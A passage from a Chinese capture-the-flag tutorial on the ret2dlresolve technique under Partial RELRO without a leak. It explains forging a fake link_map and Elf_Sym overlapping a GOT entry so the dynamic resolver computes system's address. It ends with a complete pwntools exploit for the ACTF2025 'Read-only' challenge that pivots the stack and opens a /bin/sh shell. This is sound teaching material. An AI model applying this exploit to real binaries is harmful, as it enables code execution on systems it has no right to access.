│3│/* For ELF64 the definitions are the same.  */                                    │
│4│#define ELF64_ST_VISIBILITY(o)        ELF32_ST_VISIBILITY (o)                     │
│5│/* Symbol visibility specification encoded in the st_other field.  */             │
│6│#define STV_DEFAULT        0                /* Default symbol visibility rules */ │
│7│#define STV_INTERNAL       1                /* Processor specific hidden class */ │
│8│#define STV_HIDDEN         2                /* Sym unavailable in other modules */│
│9│#define STV_PROTECTED      3                /* Not preemptible, not exported */   │
└─┴──────────────────────────────────────────────────────────────────────────────────┘
```

这两个分支的区别无非在于当前查询的符号知否是已知的

1. 若不是已知的则找到待解析函数所在文件的`link_map`，然后取出`l_addr`再计算.
2. 若是已知的则直接拿`l`的`l_addr`进行计算。

进入else分支之后，我们地址的计算方式变更为`value = l->l_addr + sym->st_value`。

那么因为原来`libc`中的`link_map`地址未知，则该`link_map`的`l_addr`值我们没有办法改变，那么如果我们能“另起炉灶”，构造一个新的的`link_map`呢？

我们构造的`link_map`要使得其：

```python
l_addr = RVA(func A) - RVA(func B)
```

其中`func A`为我们想要解析的函数，如`system`，`execve`,`func B`为当前程序已经解析的函数，如`__libc_start_main`。

```c
type = struct {
/*    0      |     4 */    Elf32_Word st_name;
/*    4      |     4 */    Elf32_Addr st_value;
/*    8      |     4 */    Elf32_Word st_size;
/*   12      |     1 */    unsigned char st_info;
/*   13      |     1 */    unsigned char st_other;
/*   14      |     2 */    Elf32_Section st_shndx;

                           /* total size (bytes):   16 */
}Elf32_Sym;

struct{
/*    0      |     4 */    Elf64_Word st_name;
/*    4      |     1 */    unsigned char st_info;
/*    5      |     1 */    unsigned char st_other;
/*    6      |     2 */    Elf64_Section st_shndx;
/*    8      |     8 */    Elf64_Addr st_value;
/*   16      |     8 */    Elf64_Xword st_size;

                           /* total size (bytes):   24 */
}Elf64_Sym;
```

然后我们再在在`got表`附近“构造”的`Elf_Sym`结构体，准确地说是恰好让结构体中的`st_value`的区域和`func B`的`got表项`重合，即借用`GOT表项`，那么此时(假设为64位)的`Elf_Sym`中的`st_name`和`st_other`字段将与`func B`的上一个GOT表项重合。

构造示意图如下：

![ret2dlresolve--4.Partial-RELRO.No-Leak](./images/22.webp)

**那么我们为什么要这么构造呢？**

此时解析出来的`value`则为：

```c
// RVA:相对虚拟地址，即函数虚拟地址相对于所处文件的加载基址的差
// VA: 虚拟地址，即函数加载到程序空间中的虚拟地址
value = l->l_addr + sym->st_value
      = ( RVA(func A) - RVA(func B) ) + VA(func B)
      = RVA(func A) + (VA(func B) - RVA(func B))
      = RVA(func A) + Libc_base
      = VA(func A)
```

`dl_fixup`得出的结果`value` “正好”是我们所需要的地址，即`dl_fixup`成功“计算出”了我们想要的恶意函数A的地址，那么接下来`dl_runtime_resolve`就会调用该地址所在的函数，目的达成。

而让伪造的`Elf_Sym`结构体落在`GOT表`附近是非常简单的，只需要在我们伪造`Elf_Dyn`时（希望读者没有忘记，这个结构体是保存各个节基址的键值对），将关键字`DT_SYMTAB`的值指向GOT表附近即可。

那么如果我们要保证`st_other`不为0，那么在64位下，需要`func B`的`got表项`的上一项必须已经初始化，并且第6个字节(索引为5)不为0，否则`st_other`还是0，没法走到else分支；

庆幸的是，64位下的GOT表项一般初始化后的的值类似于`0x7feefa1c6000`之类的值，即第6个字节为`0x7f`，那么此时我们的`st_other`不为0，满足条件。

同理，若想在32位下进行攻击，则需要保证`func B`的`got表项`的 **下两项** 已经初始化且该项的第2个字节(索引为1)不为0。

（32位和64位要求不同的根本原因就是`Elf32_Sym`和`Elf64_Sym`的字段顺序不同）

##### 2.3.2 利用

我们需要伪造我们自己的`link_map`，并将这些指针中的关键的部分指向我们`link_map`内部或者上述的`GOT表项`以减少`payload`大小，毕竟再一次地，可控区域一般情况下有限，`payload`越短越好。那么此时**我们可以简单化地将各类节和条目之前的偏移设置为0**（如`offset`，`r_info`中的`index`，一是方便计算，二是可以紧凑得压缩payload长度。

至此我们可以得出以下的构造方式（方式不唯一，知道原理即可得出自己的构造方式）：

[

![ret2dlresolve--4.Partial-RELRO.No-Leak.2](./images/23.webp)

下面以ACTF2025的Read——only来举例

```
text:0000000000401136                 endbr64
.text:000000000040113A                 push    rbp
.text:000000000040113B                 mov     rbp, rsp
.text:000000000040113E                 add     rsp, 0FFFFFFFFFFFFFF80h
.text:0000000000401142                 lea     rax, [rbp+buf]
.text:0000000000401146                 mov     edx, 800h       ; nbytes
.text:000000000040114B                 mov     rsi, rax        ; buf
.text:000000000040114E                 mov     edi, 0          ; fd
.text:0000000000401153                 call    _read
.text:0000000000401158                 mov     eax, 0
.text:000000000040115D                 leave
.text:000000000040115E                 retn
```

核心代码就这么多，题目的话是没有给到pop_rdi_ret这个gadget，那么同理我们可以把这个gadget当作一个函数解析，我们就需要伪造两个link_map，一个是pop_rdi_ret一个是system

```
from pwn import *

context.arch = "amd64"
context.log_level = "debug"
#context.terminal = ["tmux", "splitw", "-h"]

def forge_linkmap(linkmap_addr, known_libc_RVA, call_libc_RVA, known_elf_got_VA, bss_base, custom_data=b"/bin/sh\x00"):
    """
    - linkmap_addr: VA where fake link_map will be placed (e.g. bss + 0x100)
    - known_libc_RVA: RVA of a known libc symbol (e.g. libc.sym['read'])
    - call_libc_RVA: RVA of the libc symbol we want to compute VA for (e.g. system or arbitrary rdi_offset)
    - known_elf_got_VA: VA of a GOT entry to overlap with Elf64_Sym.st_value (e.g. elf.got['read'])
    - bss_base: the bss base used in exploit (used to compute r_offset same as working script)
    - custom_data: bytes to place into fake area (by default "/bin/sh\x00")
    Returns: (fake_link_map_bytes, addr_of_custom_data_if_placed_else_0)
    """
    assert isinstance(custom_data, bytes)

    # compute l_addr = RVA(funcA) - RVA(funcB)
    l_addr = call_libc_RVA - known_libc_RVA

    r_offset = bss_base + (-l_addr)
    success(hex(-l_addr))

    fake_link_map_addr = linkmap_addr
    fake_dyn_strtab_addr = fake_link_map_addr + 0x08
    fake_dyn_symtab_addr = fake_link_map_addr + 0x18
    fake_dyn_rel_addr = fake_link_map_addr + 0x28

    head = flat([
        l_addr,
        0, 0xdeadbeef,
        0, (known_elf_got_VA - 8),
        0, (fake_link_map_addr + 0x38),
        r_offset, 7
    ])

    tail = flat([
        fake_dyn_strtab_addr,
        fake_dyn_symtab_addr,
        custom_data.ljust(0x80, b"\x00"),
        fake_dyn_rel_addr
    ])

    fake_link_map = head.ljust(0x68, b"\x00") + tail

    custom_data_addr = fake_link_map_addr + 0x68 + 0x10

    return fake_link_map, custom_data_addr

def main():

    sh = process("./only_read")
    elf = ELF("./only_read")
    libc = ELF("./libc.so.6")

    leave_ret = 0x40115d
    read = 0x401142
    _dl_runtime_resolve_addr = 0x401026
    bss = elf.bss(0xA08)
    stage_offset = 0x80

    payload1 = flat([
        cyclic(0x80),
        bss + stage_offset, #注意这里输入是在bss上，但栈迁移实际上迁移到了bss + stage_offset的位置
        read,
    ])
    sh.send(payload1)

    rdi_offset = 0x10f75b
    fake_inkmap_addr1 = bss + 0x100
    fake_inkmap1, custom_data_addr1 = forge_linkmap(
        linkmap_addr=fake_inkmap_addr1,
        known_libc_RVA=libc.sym['read'],
        call_libc_RVA=rdi_offset,
        known_elf_got_VA=elf.got['read'],
        bss_base=bss,
        custom_data=b"/bin/sh\x00"
    )

    fake_inkmap_addr2 = bss + 0x200
    fake_inkmap2, custom_data_addr2 = forge_linkmap(
        linkmap_addr=fake_inkmap_addr2,
        known_libc_RVA=libc.sym['read'],
        call_libc_RVA=libc.sym['system'],
        known_elf_got_VA=elf.got['read'],
        bss_base=bss,
        custom_data=b"/bin/sh\x00"
    )

    payload2 = flat([
        _dl_runtime_resolve_addr,
        fake_inkmap_addr1, 0,
        custom_data_addr1,
        _dl_runtime_resolve_addr,
        fake_inkmap_addr2, 0,
    ])
    payload2 = payload2.ljust(0x80, b"\x00")
    payload2 += flat([bss - 8,leave_ret]) #校准rsp指向我们输入的bss
    payload2 = payload2.ljust(0x100, b"\x00")

    payload2 += fake_inkmap1
    payload2 += fake_inkmap2
#    gdb.attach(sh)
    sh.send(payload2)
    sh.interactive()

if __name__ == "__main__":
    main()
```
